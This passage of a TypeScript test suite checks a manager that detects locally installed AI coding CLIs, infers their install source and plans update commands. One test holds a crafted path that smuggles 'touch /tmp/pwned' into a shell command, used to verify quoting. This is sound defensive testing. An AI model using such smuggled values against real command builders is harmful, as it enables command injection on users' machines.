import {
  accessSync,
  chmodSync,
  constants,
  existsSync,
  readFileSync,
  mkdirSync,
  mkdtempSync,
  realpathSync,
  renameSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { buildApp } from "./app.js";
import {
  AgentCliManager,
  compareVersions,
  inferSource,
  inferWindowsSource,
  isConflicting,
  lastLine,
  mergePath,
  nodeRangeSatisfied,
  nvmBinDirs,
  npmCacheDir,
  npmDownloadFingerprint,
  retryableFailure,
  exitFailure,
  safeWindowsPath,
  windowsNpmFor,
  pathFromEnvOutput,
  pathHasDir,
  AGENT_CLI_TOOLS,
  OFFICIAL_INSTALLERS,
  installerCommand,
  planInstall,
  planUpdate,
  shellQuote,
  withPath,
  type BundledNpm,
  type PlanContext,
  type RunProbe,
  type SpawnUpgrade,
  type UpgradeChild,
} from "./agent-clis.js";
import { npmRenameCollision, npmRetirePath } from "./npm-rename-recovery.js";
import type { AgentCliInfo, LocalProviderInfo } from "@superhive/protocol";
import { BeeStatusProbe } from "./bee-config.js";
import type { SpawnAgent } from "./local-agents.js";
import { RuntimeCredentialStore } from "./runtime-credentials.js";
import type { ProxyEnvPatch, SystemProxyReader } from "./network-proxy.js";

let dirs: string[] = [];
afterEach(() => {
  vi.useRealTimers();
  for (const dir of dirs) rmSync(dir, { recursive: true, force: true });
  dirs = [];
});

const exists =
  (...files: string[]): PlanContext["isExecutable"] =>
  (file) =>
    files.includes(file);

const mac = (files: string[] = [], npm?: string): PlanContext => ({
  platform: "darwin",
  isExecutable: exists(...files),
  npm,
});

describe("inferSource", () => {
  it("only treats an application bundle as app-managed on macOS", () => {
    const file = "/opt/tools.app/Contents/bin/codex";
    expect(inferSource(file, file, "darwin")).toBe("app");
    expect(inferSource(file, file, "linux")).toBe("unknown");
  });

  it.each([
    [
      "/Users/a/.nvm/versions/node/v22.1.0/bin/codex",
      "/Users/a/.nvm/versions/node/v22.1.0/lib/node_modules/@openai/codex/bin/codex.js",
      "nvm",
    ],
    ["/opt/homebrew/bin/codex", "/opt/homebrew/Caskroom/codex/0.146.0/codex", "homebrew"],
    ["/usr/local/bin/gemini", "/usr/local/Cellar/gemini-cli/0.13.0/bin/gemini", "homebrew"],
    [
      "/opt/homebrew/bin/claude",
      "/opt/homebrew/lib/node_modules/@anthropic-ai/claude-code/cli.js",
      "homebrew",
    ],
    ["/Users/a/.volta/bin/claude", "/Users/a/.volta/bin/volta-shim", "volta"],
    ["/Users/a/.local/state/fnm_multishells/123/bin/codex", "/x/codex.js", "fnm"],
    ["/Users/a/.local/share/mise/installs/node/22/bin/codex", "/x/codex.js", "mise"],
    ["/Users/a/.bun/bin/omp", "/Users/a/.bun/bin/omp", "bun"],
    [
      "/Users/a/Library/pnpm/codex",
      "/Users/a/Library/pnpm/global/5/node_modules/@openai/codex/bin/codex.js",
      "pnpm",
    ],
    ["/Users/a/.local/bin/claude", "/Users/a/.local/share/claude/versions/2.1.0", "native"],
    [
      "/Users/a/.local/bin/codex",
      "/Users/a/.codex/packages/standalone/releases/0.170.0-aarch64/codex",
      "native",
    ],
    [
      "/Users/a/.npm-global/bin/codex",
      "/Users/a/.npm-global/lib/node_modules/@openai/codex/bin/codex.js",
      "npm",
    ],
    ["/usr/local/bin/copilot", "/usr/local/lib/node_modules/@github/copilot/npm-loader.js", "npm"],
    ["/Users/a/.nix-profile/bin/omp", "/nix/store/abc-omp/bin/omp", "unknown"],
    ["/Users/a/bin/opencode", "/Users/a/bin/opencode", "unknown"],
    [
      "/Users/a/.npm-global/bin/gemini",
      "/Users/a/.npm-global/lib/node_modules/@google/gemini-cli/bundle/gemini.js",
      "npm",
    ],
    // agy 官方脚本装的单个原生程序；别处的同名程序认不出来源
    ["/Users/a/.local/bin/agy", "/Users/a/.local/bin/agy", "native"],
    ["/Users/a/bin/agy", "/Users/a/bin/agy", "unknown"],
    // 只认 agy：~/.local/bin 里的其他原生程序不受影响
    ["/Users/a/.local/bin/omp", "/Users/a/.local/bin/omp", "unknown"],
    // grok 官方脚本：~/.grok/bin/grok 软链到 ~/.grok/downloads 里带版本号的程序；/usr/local/bin 里再软链一层也认得
    ["/Users/a/.grok/bin/grok", "/Users/a/.grok/downloads/grok-1.0.98-macos-aarch64", "native"],
    ["/usr/local/bin/grok", "/Users/a/.grok/downloads/grok-1.0.98-macos-aarch64", "native"],
    [
      "/Users/a/.npm-global/bin/grok",
      "/Users/a/.npm-global/lib/node_modules/@xai-official/grok/bin/grok",
      "npm",
    ],
    // Qoder 官方脚本：~/.local/bin/qodercli 软链到 ~/.qoder/bin/qodercli/qodercli-<版本>（国内版 .qoder-cn、qoderclicn）
    ["/Users/a/.local/bin/qodercli", "/Users/a/.qoder/bin/qodercli/qodercli-1.1.106", "native"],
    [
      "/Users/a/.local/bin/qoderclicn",
      "/Users/a/.qoder-cn/bin/qoderclicn/qoderclicn-1.1.106",
      "native",
    ],
    [
      "/Users/a/.npm-global/bin/qodercli",
      "/Users/a/.npm-global/lib/node_modules/@qoder-ai/qodercli/bin/qodercli",
      "npm",
    ],
    // Kimi Code 官方脚本装的单个原生程序；npm 装的是 node_modules 里的入口
    ["/Users/a/.kimi-code/bin/kimi", "/Users/a/.kimi-code/bin/kimi", "native"],
    [
      "/Users/a/.npm-global/bin/kimi",
      "/Users/a/.npm-global/lib/node_modules/@moonshot-ai/kimi-code/dist/cli.js",
      "npm",
    ],
    ["/Users/a/bin/kimi", "/Users/a/bin/kimi", "unknown"],
    // Kiro CLI 官方脚本装的单个原生程序；别处的同名程序认不出来源
    ["/Users/a/.local/bin/kiro-cli", "/Users/a/.local/bin/kiro-cli", "native"],
    ["/Users/a/bin/kiro-cli", "/Users/a/bin/kiro-cli", "unknown"],
    // Qwen Code、CodeBuddy Code 只在 npm 上
    [
      "/Users/a/.npm-global/bin/qwen",
      "/Users/a/.npm-global/lib/node_modules/@qwen-code/qwen-code/cli.js",
      "npm",
    ],
    [
      "/Users/a/.npm-global/bin/codebuddy",
      "/Users/a/.npm-global/lib/node_modules/@tencent-ai/codebuddy-code/bin/codebuddy",
      "npm",
    ],
  ])("%s → %s", (launcher, real, source) => {
    expect(inferSource(launcher, real)).toBe(source);
  });
});

describe("inferWindowsSource", () => {
  const clis = "C:\\Users\\me\\AppData\\Roaming\\SuperHive\\agent-clis";
  it.each([
    // 桌面端用自带 npm 装进 agent-clis 的：以前一律显示「来源不明」
    [
      `${clis}\\codex.cmd`,
      `${clis}\\codex.cmd`,
      `${clis}\\node_modules\\@openai\\codex\\bin\\codex.js`,
      "npm",
    ],
    // 不分大小写、目录末尾带不带反斜杠都认
    [`${clis.toLowerCase()}\\claude.cmd`, `${clis}\\claude.cmd`, `${clis}\\claude.cmd`, "npm"],
    [
      "C:\\Users\\me\\AppData\\Roaming\\npm\\claude.cmd",
      "C:\\Users\\me\\AppData\\Roaming\\npm\\claude.cmd",
      "C:\\Users\\me\\AppData\\Roaming\\npm\\node_modules\\@anthropic-ai\\claude-code\\cli.js",
      "npm",
    ],
    [
      "C:\\Program Files\\nodejs\\codex.cmd",
      "C:\\Program Files\\nodejs\\codex.cmd",
      "C:\\Program Files\\nodejs\\node_modules\\@openai\\codex\\bin\\codex.js",
      "npm",
    ],
    // nvm-windows：PATH 上是 C:\nvm4w\nodejs 软链，解开后在 …\nvm\v22.x
    [
      "C:\\nvm4w\\nodejs\\codex.cmd",
      "C:\\Users\\me\\AppData\\Local\\nvm\\v22.22.3\\codex.cmd",
      "C:\\nvm4w\\nodejs\\node_modules\\@openai\\codex\\bin\\codex.js",
      "nvm",
    ],
    [
      "C:\\Program Files\\nodejs\\gemini.cmd",
      "C:\\Users\\me\\AppData\\Roaming\\nvm\\v20.11.0\\gemini.cmd",
      "C:\\Program Files\\nodejs\\node_modules\\@google\\gemini-cli\\dist\\index.js",
      "nvm",
    ],
    [
      "C:\\Users\\me\\AppData\\Local\\pnpm\\codex.cmd",
      "C:\\Users\\me\\AppData\\Local\\pnpm\\codex.cmd",
      "C:\\Users\\me\\AppData\\Local\\pnpm\\global\\5\\node_modules\\@openai\\codex\\bin\\codex.js",
      "pnpm",
    ],
    [
      "C:\\Users\\me\\AppData\\Local\\Volta\\bin\\claude.exe",
      "C:\\Users\\me\\AppData\\Local\\Volta\\bin\\claude.exe",
      "C:\\Users\\me\\AppData\\Local\\Volta\\bin\\claude.exe",
      "volta",
    ],
    [
      "C:\\Users\\me\\.bun\\bin\\omp.exe",
      "C:\\Users\\me\\.bun\\bin\\omp.exe",
      "C:\\Users\\me\\.bun\\bin\\omp.exe",
      "bun",
    ],
    [
      "C:\\Users\\me\\.local\\bin\\claude.exe",
      "C:\\Users\\me\\.local\\bin\\claude.exe",
      "C:\\Users\\me\\.local\\bin\\claude.exe",
      "native",
    ],
    [
      "C:\\Users\\me\\.grok\\bin\\grok.exe",
      "C:\\Users\\me\\.grok\\bin\\grok.exe",
      "C:\\Users\\me\\.grok\\bin\\grok.exe",
      "native",
    ],
    ["C:\\tools\\opencode.exe", "C:\\tools\\opencode.exe", "C:\\tools\\opencode.exe", "unknown"],
  ])("%s → %s", (launcher, real, target, source) => {
    expect(inferWindowsSource(launcher, real, target, `${clis}\\`)).toBe(source);
  });

  it("without the desktop's agent-clis dir still tells npm installs by their node_modules target", () => {
    expect(
      inferWindowsSource(
        `${clis}\\codex.cmd`,
        `${clis}\\codex.cmd`,
        `${clis}\\node_modules\\@openai\\codex\\bin\\codex.js`,
      ),
    ).toBe("npm");
    expect(
      inferWindowsSource("C:\\tools\\codex.cmd", "C:\\tools\\codex.cmd", "C:\\tools\\codex.cmd"),
    ).toBe("unknown");
  });
});

describe("planUpdate", () => {
  const install = (tool: string, file: string, real = file) => ({
    path: file,
    realPath: real,
    source: inferSource(file, real),
  });

  it("uses the official installer's own update for native installs", () => {
    expect(
      planUpdate(
        "claude",
        install(
          "claude",
          "/Users/a/.local/bin/claude",
          "/Users/a/.local/share/claude/versions/2.1.0",
        ),
        mac(),
      ),
    ).toEqual({ kind: "anchored", command: "'/Users/a/.local/bin/claude' update" });
    const codex = planUpdate(
      "codex",
      install(
        "codex",
        "/Users/a/.local/bin/codex",
        "/Users/a/.codex/packages/standalone/releases/0.170.0/codex",
      ),
      mac(),
    );
    expect(codex.kind).toBe("anchored");
    expect(codex.kind === "anchored" && codex.command).toContain(
      "CODEX_INSTALL_DIR='/Users/a/.local/bin' CODEX_HOME='/Users/a/.codex' bash -c",
    );
    expect(
      planUpdate(
        "grok",
        install(
          "grok",
          "/usr/local/bin/grok",
          "/Users/a/.grok/downloads/grok-1.0.98-macos-aarch64",
        ),
        mac(),
      ),
    ).toEqual({ kind: "anchored", command: "'/usr/local/bin/grok' update" });
    expect(
      planUpdate(
        "qoder",
        install(
          "qoder",
          "/Users/a/.local/bin/qodercli",
          "/Users/a/.qoder/bin/qodercli/qodercli-1.1.106",
        ),
        mac(),
      ),
    ).toEqual({ kind: "anchored", command: "'/Users/a/.local/bin/qodercli' update" });
    expect(
      planUpdate(
        "qodercn",
        install(
          "qodercn",
          "/Users/a/.local/bin/qoderclicn",
          "/Users/a/.qoder-cn/bin/qoderclicn/qoderclicn-1.1.106",
        ),
        mac(),
      ),
    ).toEqual({ kind: "anchored", command: "'/Users/a/.local/bin/qoderclicn' update" });
    expect(planUpdate("kimi", install("kimi", "/Users/a/.kimi-code/bin/kimi"), mac())).toEqual({
      kind: "anchored",
      command: "'/Users/a/.kimi-code/bin/kimi' upgrade --yes",
    });
  });

  it("anchors Homebrew installs to the brew next to them, and refuses when brew isn't there", () => {
    const cask = install(
      "codex",
      "/opt/homebrew/bin/codex",
      "/opt/homebrew/Caskroom/codex/0.1/codex",
    );
    expect(planUpdate("codex", cask, mac(["/opt/homebrew/bin/brew"]))).toEqual({
      kind: "anchored",
      command: "'/opt/homebrew/bin/brew' upgrade --cask codex",
    });
    const formula = install(
      "opencode",
      "/opt/homebrew/bin/opencode",
      "/opt/homebrew/Cellar/opencode/1.0/bin/opencode",
    );
    expect(planUpdate("copilot", formula, mac(["/opt/homebrew/bin/brew"]))).toEqual({
      kind: "anchored",
      command: "'/opt/homebrew/bin/brew' upgrade opencode",
    });
    const missing = planUpdate("codex", cask, mac());
    expect(missing).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.noManager" },
    });
  });

  it("anchors npm to the node manager that owns the install", () => {
    const bin = "/Users/a/.nvm/versions/node/v22.1.0/bin";
    const plan = planUpdate(
      "codex",
      install(
        "codex",
        `${bin}/codex`,
        "/Users/a/.nvm/versions/node/v22.1.0/lib/node_modules/@openai/codex/bin/codex.js",
      ),
      mac([`${bin}/npm`]),
    );
    expect(plan).toEqual({
      kind: "anchored",
      command: `PATH='${bin}':"$PATH" '${bin}/npm' i -g @openai/codex@latest`,
    });
    // 同目录没有 npm：不猜，交给人
    expect(
      planUpdate(
        "codex",
        install("codex", `${bin}/codex`, `${bin}/../lib/node_modules/@openai/codex/x.js`),
        mac(),
      ),
    ).toMatchObject({ kind: "manual", reasonText: { params: { manager: "npm" } } });
  });

  it("writes npm installs with a custom prefix back to that prefix", () => {
    const plan = planUpdate(
      "copilot",
      install(
        "copilot",
        "/Users/a/.npm-global/bin/copilot",
        "/Users/a/.npm-global/lib/node_modules/@github/copilot/npm-loader.js",
      ),
      mac([], "/usr/local/bin/npm"),
    );
    expect(plan).toEqual({
      kind: "anchored",
      command: "'/usr/local/bin/npm' i -g --prefix '/Users/a/.npm-global' @github/copilot@latest",
    });
  });

  it("prefers the tool's own update with the anchored package manager as fallback", () => {
    const plan = planUpdate(
      "claude",
      install(
        "claude",
        "/Users/a/.npm-global/bin/claude",
        "/Users/a/.npm-global/lib/node_modules/@anthropic-ai/claude-code/bin/claude.exe",
      ),
      mac([], "/usr/local/bin/npm"),
    );
    expect(plan.kind === "anchored" && plan.command).toBe(
      "npm_config_allow_scripts=@anthropic-ai/claude-code npm_config_ignore_scripts=false npm_config_include=optional " +
        "'/Users/a/.npm-global/bin/claude' update || '/usr/local/bin/npm' i -g --prefix '/Users/a/.npm-global' " +
        "@anthropic-ai/claude-code@latest --ignore-scripts=false --include=optional --allow-scripts=@anthropic-ai/claude-code",
    );
  });

  it("refuses sources it can't recognise, on Windows too", () => {
    expect(planUpdate("copilot", install("copilot", "/Users/a/bin/copilot"), mac())).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.unknownSource" },
    });
    expect(
      planUpdate("copilot", install("copilot", "C:/npm/copilot.cmd"), {
        ...mac(),
        platform: "win32",
      }),
    ).toMatchObject({ kind: "manual", reasonText: { key: "agentCli.manual.windowsUnknownNpm" } });
  });

  it("suggests a copyable command for manual-only updates, but only when it knows one", () => {
    const cask = install(
      "codex",
      "/opt/homebrew/bin/codex",
      "/opt/homebrew/Caskroom/codex/0.1/codex",
    );
    expect(planUpdate("codex", cask, mac())).toMatchObject({
      kind: "manual",
      command: "brew upgrade --cask codex",
    });
    const nvm = "/Users/a/.nvm/versions/node/v22.1.0/bin";
    expect(
      planUpdate(
        "gemini",
        install("gemini", `${nvm}/gemini`, `${nvm}/../lib/node_modules/@google/gemini-cli/x.js`),
        mac(),
      ),
    ).toMatchObject({ kind: "manual", command: "npm i -g @google/gemini-cli@latest" });
    // 认不出来源：只给它自带的升级命令（锚定到这一处），没有就不给
    expect(planUpdate("codex", install("codex", "/Users/a/bin/codex"), mac())).toMatchObject({
      kind: "manual",
      command: "'/Users/a/bin/codex' update",
    });
    expect(
      planUpdate("copilot", install("copilot", "/Users/a/bin/copilot"), mac()),
    ).not.toHaveProperty("command");
    expect(
      planUpdate(
        "claude",
        { path: "/a\n/claude", realPath: "/a/claude", source: "unknown" },
        mac(),
      ),
    ).not.toHaveProperty("command");
    expect(
      planUpdate("copilot", install("copilot", "C:/npm/copilot.cmd"), {
        ...mac(),
        platform: "win32",
      }),
    ).toMatchObject({ kind: "manual", command: "npm i -g @github/copilot@latest" });
    expect(
      planUpdate(
        "omp",
        install("omp", "/nix/store/abc-omp/bin/omp", "/nix/store/abc-omp/bin/omp"),
        mac(),
      ),
    ).not.toHaveProperty("command");
  });

  it("quotes paths so they can't inject shell syntax", () => {
    const evil = "/Users/a/x'; touch /tmp/pwned; echo '/.local/bin/claude";
    const plan = planUpdate(
      "claude",
      { path: evil, realPath: "/Users/a/.local/share/claude/versions/1", source: "native" },
      mac(),
    );
    expect(plan).toEqual({ kind: "anchored", command: `${shellQuote(evil)} update` });
    expect(shellQuote(evil)).toBe(
      `'/Users/a/x'\\''; touch /tmp/pwned; echo '\\''/.local/bin/claude'`,
    );
    // 换行、相对路径一律不拼
    expect(
      planUpdate("claude", { path: "/a\n/claude", realPath: "/a/claude", source: "native" }, mac()),
    ).toMatchObject({ kind: "manual" });
    expect(
      planUpdate("claude", { path: "claude", realPath: "claude", source: "native" }, mac()),
    ).toMatchObject({ kind: "manual" });
  });
});

describe("versions", () => {
  it("compares semver including prereleases", () => {
    expect(compareVersions("2.1.327", "2.1.283")).toBe(1);
    expect(compareVersions("0.170.0", "0.170.0")).toBe(0);
    expect(compareVersions("1.0.0-beta.2", "1.0.0")).toBe(-1);
    expect(compareVersions("1.0.0-beta.10", "1.0.0-beta.2")).toBe(1);
    expect(compareVersions("2026.11.5", "2026.5.7")).toBe(1);
    expect(compareVersions("abc", "1.0.0")).toBeUndefined();
  });

  it.each([
    [">=22.19.0", "22.19.0", true],
    [">=22.19.0", "22.18.9", false],
    [">=18 <21 || >=22", "20.5.0", true],
    [">=18 <21 || >=22", "21.0.0", false],
    ["^18.17.0 || >=20", "18.16.0", false],
    ["^18.17.0 || >=20", "18.20.1", true],
    ["~20.1", "20.2.0", false],
    ["18.x", "18.9.1", true],
    ["18 - 20", "20.11.0", true],
    [">= 24.16", "24.16.0", true],
    [">24", "24.0.0", false],
    ["*", "16.0.0", true],
    ["latest", "22.0.0", undefined],
  ])("node %s with %s → %s", (range, version, expected) => {
    expect(nodeRangeSatisfied(range, version)).toBe(expected);
  });
});

describe("helpers", () => {
  it("reads PATH from noisy login shell output and merges", () => {
    expect(pathFromEnvOutput("Welcome!\nPATH=relative\nHOME=/x\nPATH=/a/bin:/b\n")).toBe(
      "/a/bin:/b",
    );
    expect(mergePath("/a:/b", "/b:/c::rel")).toBe("/a:/b:/c");
  });

  it("keeps the last non-empty line, strips color and caps length", () => {
    expect(lastLine("\u001b[32mfetching\u001b[0m\r50%\r100%\n\n")).toBe("100%");
    expect(lastLine("x".repeat(300))?.length).toBe(200);
    expect(lastLine("\n \n")).toBeUndefined();
  });

  it("flags conflicts only when versions differ or some can't run", () => {
    expect(isConflicting([{ version: "1.0.0", runnable: true }])).toBe(false);
    expect(
      isConflicting([
        { version: "1.0.0", runnable: true },
        { version: "1.0.0", runnable: true },
      ]),
    ).toBe(false);
    expect(
      isConflicting([
        { version: "1.0.0", runnable: true },
        { version: "1.1.0", runnable: true },
      ]),
    ).toBe(true);
    expect(
      isConflicting([
        { version: "1.0.0", runnable: true },
        { version: null, runnable: false },
      ]),
    ).toBe(true);
  });
});

/* ---------- 探测与升级：用临时目录里的假 CLI，不碰真实安装 ---------- */

function sandbox() {
  // macOS 的临时目录经 /var → /private/var 链接：按真实路径算，和探测结果一致
  const root = realpathSync(mkdtempSync(path.join(tmpdir(), "hive-clis-")));
  dirs.push(root);
  const bin = (name: string) => {
    const dir = path.join(root, name);
    mkdirSync(dir, { recursive: true });
    return dir;
  };
  const script = (dir: string, name: string, body: string) => {
    const file = path.join(dir, name);
    writeFileSync(file, `#!/bin/sh\n${body}\n`);
    chmodSync(file, 0o755);
    return file;
  };
  return { root, bin, script };
}

class FakeUpgrade implements UpgradeChild {
  outputs: Array<(chunk: string) => void> = [];
  exits: Array<(code: number | null, error?: Error) => void> = [];
  killed = false;
  onOutput(listener: (chunk: string) => void) {
    this.outputs.push(listener);
  }
  onExit(listener: (code: number | null, error?: Error) => void) {
    this.exits.push(listener);
  }
  kill() {
    this.killed = true;
  }
  write(text: string) {
    for (const listener of this.outputs) listener(text);
  }
  exit(code: number | null) {
    for (const listener of this.exits) listener(code);
  }
}

function manager(options: {
  loginPath: string;
  extraDirs?: string[];
  latest?: Record<string, string>;
  engines?: Record<string, string>;
  spawn?: SpawnUpgrade;
  upgradeTimeoutMs?: number;
  stallMs?: number;
  maxConcurrent?: number;
  env?: NodeJS.ProcessEnv;
  downloadActivity?: () => string;
  activityPollMs?: number;
  maxAttempts?: number;
  runProbe?: RunProbe;
  proxyEnv?: () => ProxyEnvPatch | undefined;
}) {
  const fetchJson = vi.fn(async (url: string) => {
    const tags = /\/-\/package\/(.+)\/dist-tags$/.exec(url);
    if (tags) {
      const latest = options.latest?.[decodeURIComponent(tags[1]!)];
      return latest ? { latest } : undefined;
    }
    const engines = /registry\.npmjs\.org\/(.+)\/[^/]+$/.exec(url);
    const node = engines && options.engines?.[decodeURIComponent(engines[1]!)];
    return node ? { engines: { node } } : {};
  });
  const spawnUpgrade = options.spawn ?? vi.fn<SpawnUpgrade>(() => new FakeUpgrade());
  return {
    fetchJson,
    spawnUpgrade,
    clis: new AgentCliManager({
      platform: "darwin",
      home: "/nonexistent-home",
      env: { PATH: "/usr/bin:/bin", HOME: "/nonexistent-home", ...options.env },
      loginPath: async () => options.loginPath,
      extraDirs: options.extraDirs ?? [],
      fetchJson,
      spawnUpgrade,
      retryDelayMs: 5,
      ...(options.runProbe ? { runProbe: options.runProbe } : {}),
      ...(options.proxyEnv ? { proxyEnv: options.proxyEnv } : {}),
      ...(options.downloadActivity ? { downloadActivity: options.downloadActivity } : {}),
      ...(options.activityPollMs ? { activityPollMs: options.activityPollMs } : {}),
      ...(options.maxAttempts ? { maxAttempts: options.maxAttempts } : {}),
      ...(options.upgradeTimeoutMs ? { upgradeTimeoutMs: options.upgradeTimeoutMs } : {}),
      ...(options.stallMs ? { stallMs: options.stallMs } : {}),
      ...(options.maxConcurrent ? { maxConcurrent: options.maxConcurrent } : {}),
    }),
  };
}

describe("AgentCliManager detection", () => {
  it("uses the macOS app CLI when the PATH entry is missing and deduplicates app links", async () => {
    const codex =
      "/Applications/ChatGPT.app/Contents/Resources/codex-cli/CodexCLI.app/Contents/MacOS/codex";
    const dsh = "/Applications/DeepSeek Harness.app/Contents/Resources/runtime/cli/bin/dsh";
    const link = "/opt/homebrew/bin/dsh";
    const clis = new AgentCliManager({
      platform: "darwin",
      home: "/nonexistent",
      env: { PATH: "/usr/bin" },
      loginPath: async () => "/opt/homebrew/bin",
      isExecutable: (file) => [codex, dsh, link].includes(file),
      realpath: (file) => (file === link ? dsh : file),
      runProbe: async () => ({ code: 0, stdout: "0.178.0-alpha.5", stderr: "" }),
      fetchJson: async () => ({ latest: "99.0.0" }),
    });
    expect((await clis.commandPath())!.split(":")).toEqual(
      expect.arrayContaining([path.dirname(codex), path.dirname(dsh)]),
    );
    const targets = await clis.launchTargets();
    expect(targets.codex).toMatchObject({ path: codex, runnable: true });
    expect(targets.dsh).toMatchObject({ path: link, realPath: dsh });
    const list = await clis.list();
    for (const tool of ["codex", "dsh"] as const) {
      const info = list.find((i) => i.tool === tool)!;
      expect(info.installations).toHaveLength(1);
      expect(info.status).toBe("ok");
    }
  });

  it("keeps standalone CLIs ahead of app fallbacks and preserves their update checks", async () => {
    const standalone = "/usr/local/bin/codex";
    const clis = new AgentCliManager({
      platform: "darwin",
      home: "/nonexistent",
      env: { PATH: "/usr/bin" },
      loginPath: async () => "/usr/local/bin",
      isExecutable: (file) => file === standalone || file.endsWith("MacOS/codex"),
      realpath: (file) => file,
      runProbe: async () => ({ code: 0, stdout: "0.170.0", stderr: "" }),
      fetchJson: async () => ({ latest: "0.178.0" }),
    });
    expect((await clis.launchTargets()).codex?.path).toBe(standalone);
    expect((await clis.list()).find((i) => i.tool === "codex")?.updateAvailable).toBe(true);
  });

  it("finds installs on the login PATH and in extra dirs, dedupes symlinks and flags conflicts", async () => {
    const { bin, script, root } = sandbox();
    // 自定义前缀的 npm 全局安装：bin/codex → lib/node_modules/@openai/codex/bin/codex.js
    const prefix = path.join(root, ".npm-global");
    const pkgBin = bin(".npm-global/lib/node_modules/@openai/codex/bin");
    const real = script(pkgBin, "codex.js", 'echo "codex-cli 0.160.0"');
    const globalBin = bin(".npm-global/bin");
    symlinkSync(real, path.join(globalBin, "codex"));
    // 同一处又经另一个 PATH 目录链接过来：按真实路径去重
    const alias = bin("alias");
    symlinkSync(real, path.join(alias, "codex"));
    // 兜底目录里还有一份旧版，不在登录 PATH 上
    const extra = bin("extra");
    script(extra, "codex", 'echo "0.150.0"');
    // 装了但跑不起来
    script(globalBin, "copilot", 'echo "Error: Node 18 is too old" >&2; exit 1');
    const npm = script(bin("node/bin"), "npm", "exit 0");

    const { clis } = manager({
      loginPath: `${globalBin}:${alias}:${path.dirname(npm)}`,
      extraDirs: [extra],
      latest: { "@openai/codex": "0.170.0", "@github/copilot": "1.0.114" },
    });
    const list = await clis.list();
    expect(list.map((item) => item.tool)).toEqual([
      "claude",
      "codex",
      "copilot",
      "opencode",
      "omp",
      "openclaw",
      "gemini",
      "agy",
      "grok",
      "qoder",
      "qodercn",
      "kimi",
      "dsh",
      "qwen",
      "codebuddy",
      "mcode",
      "hermes",
      "kiro",
      "picli",
    ]);
    const codex = list.find((item) => item.tool === "codex")!;
    expect(codex).toMatchObject({
      status: "ok",
      version: "0.160.0",
      latest: "0.170.0",
      updateAvailable: true,
      conflict: true,
      plan: {
        kind: "anchored",
        command: `${shellQuote(npm)} i -g --prefix ${shellQuote(prefix)} @openai/codex@latest`,
      },
    });
    expect(codex.installations).toHaveLength(2);
    expect(codex.installations[0]).toMatchObject({
      path: path.join(globalBin, "codex"),
      source: "npm",
      pathDefault: true,
      runnable: true,
    });
    expect(codex.installations[1]).toMatchObject({ version: "0.150.0", pathDefault: false });

    const copilot = list.find((item) => item.tool === "copilot")!;
    expect(copilot).toMatchObject({ status: "broken", version: null, updateAvailable: true });
    expect(copilot.installations[0]!.error).toContain("Node 18 is too old");

    expect(list.find((item) => item.tool === "claude")).toMatchObject({
      status: "notInstalled",
      installations: [],
    });
  });

  it("refuses to offer an update the local Node can't run", async () => {
    const { bin, script } = sandbox();
    const nvm = bin(".nvm/versions/node/v20.1.0/bin");
    const pkg = bin(".nvm/versions/node/v20.1.0/lib/node_modules/openclaw");
    const real = script(pkg, "openclaw.mjs", 'echo "OpenClaw 2026.5.7"');
    symlinkSync(real, path.join(nvm, "openclaw"));
    script(nvm, "node", 'echo "v20.1.0"');
    script(nvm, "npm", "exit 0");
    const { clis } = manager({
      loginPath: nvm,
      latest: { openclaw: "2026.11.5" },
      engines: { openclaw: ">=24.16.0" },
    });
    const openclaw = (await clis.list()).find((item) => item.tool === "openclaw")!;
    expect(openclaw).toMatchObject({
      updateAvailable: true,
      nodeGap: { required: ">=24.16.0", current: "20.1.0" },
    });
    await expect(
      clis.upgrade("openclaw", (openclaw.plan as { command: string }).command),
    ).rejects.toMatchObject({ code: "AGENT_CLI_NODE_TOO_OLD" });
  });

  it("shows the latest version as unknown when the registry can't be reached", async () => {
    const { bin, script } = sandbox();
    const dir = bin("native");
    const claudeBin = script(dir, "claude", 'echo "2.1.0 (Claude Code)"');
    script(dir, "copilot", 'echo "1.0.88"');
    const { clis } = manager({ loginPath: dir });
    const list = await clis.list();
    const claude = list.find((item) => item.tool === "claude")!;
    expect(claude).toMatchObject({ version: "2.1.0", latest: null, updateAvailable: false });
    // 认不出来源：自带升级子命令的交给它自己（它认得自己的安装方式），没有的不给命令
    expect(claude.plan).toEqual({ kind: "anchored", command: `${shellQuote(claudeBin)} update` });
    expect(list.find((item) => item.tool === "copilot")!.plan).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.unknownSource" },
    });
  });
});

function executable(file: string): boolean {
  try {
    if (!statSync(file).isFile()) return false;
    accessSync(file, constants.X_OK);
    return true;
  } catch {
    return false;
  }
}

describe("nvm fallback dirs", () => {
  const nvm = "/Users/rd/.nvm";
  const versions = "/Users/rd/.nvm/versions/node";
  const dirsOf = (installed: string[], aliases: Record<string, string> = {}) =>
    nvmBinDirs(
      nvm,
      (dir) => (dir === versions ? [...installed] : []),
      (file) => {
        const name = path.relative(path.join(nvm, "alias"), file);
        return name in aliases ? `${aliases[name]}\n` : undefined;
      },
    ).map((dir) => path.basename(path.dirname(dir)));

  it("orders by version, newest first, not by name", () => {
    // 按字符串排 v9 会在 v22 后面、v10 在 v9 前面
    expect(dirsOf(["v10.0.0", "v22.12.0", "v9.11.2", "v22.9.0", "v24.1.0"])).toEqual([
      "v24.1.0",
      "v22.12.0",
      "v22.9.0",
      "v10.0.0",
      "v9.11.2",
    ]);
  });

  it("puts the default version first: exact, major only, major.minor", () => {
    const installed = ["v20.11.1", "v22.9.0", "v22.12.0", "v24.1.0"];
    expect(dirsOf(installed, { default: "v22.9.0" })[0]).toBe("v22.9.0");
    expect(dirsOf(installed, { default: "22" })).toEqual([
      "v22.12.0",
      "v24.1.0",
      "v22.9.0",
      "v20.11.1",
    ]);
    expect(dirsOf(installed, { default: "20.11" })[0]).toBe("v20.11.1");
  });

  it("follows lts/* through its codename the way nvm does", () => {
    const installed = ["v22.12.0", "v24.11.1", "v25.0.0"];
    expect(
      dirsOf(installed, {
        default: "lts/*",
        "lts/*": "lts/krypton",
        "lts/krypton": "v24.11.1",
      })[0],
    ).toBe("v24.11.1");
    // 指向别名的别名
    expect(dirsOf(installed, { default: "work", work: "22" })[0]).toBe("v22.12.0");
  });

  it("keeps newest first when default has no preference or can't be resolved", () => {
    const installed = ["v20.11.1", "v22.12.0"];
    const newest = ["v22.12.0", "v20.11.1"];
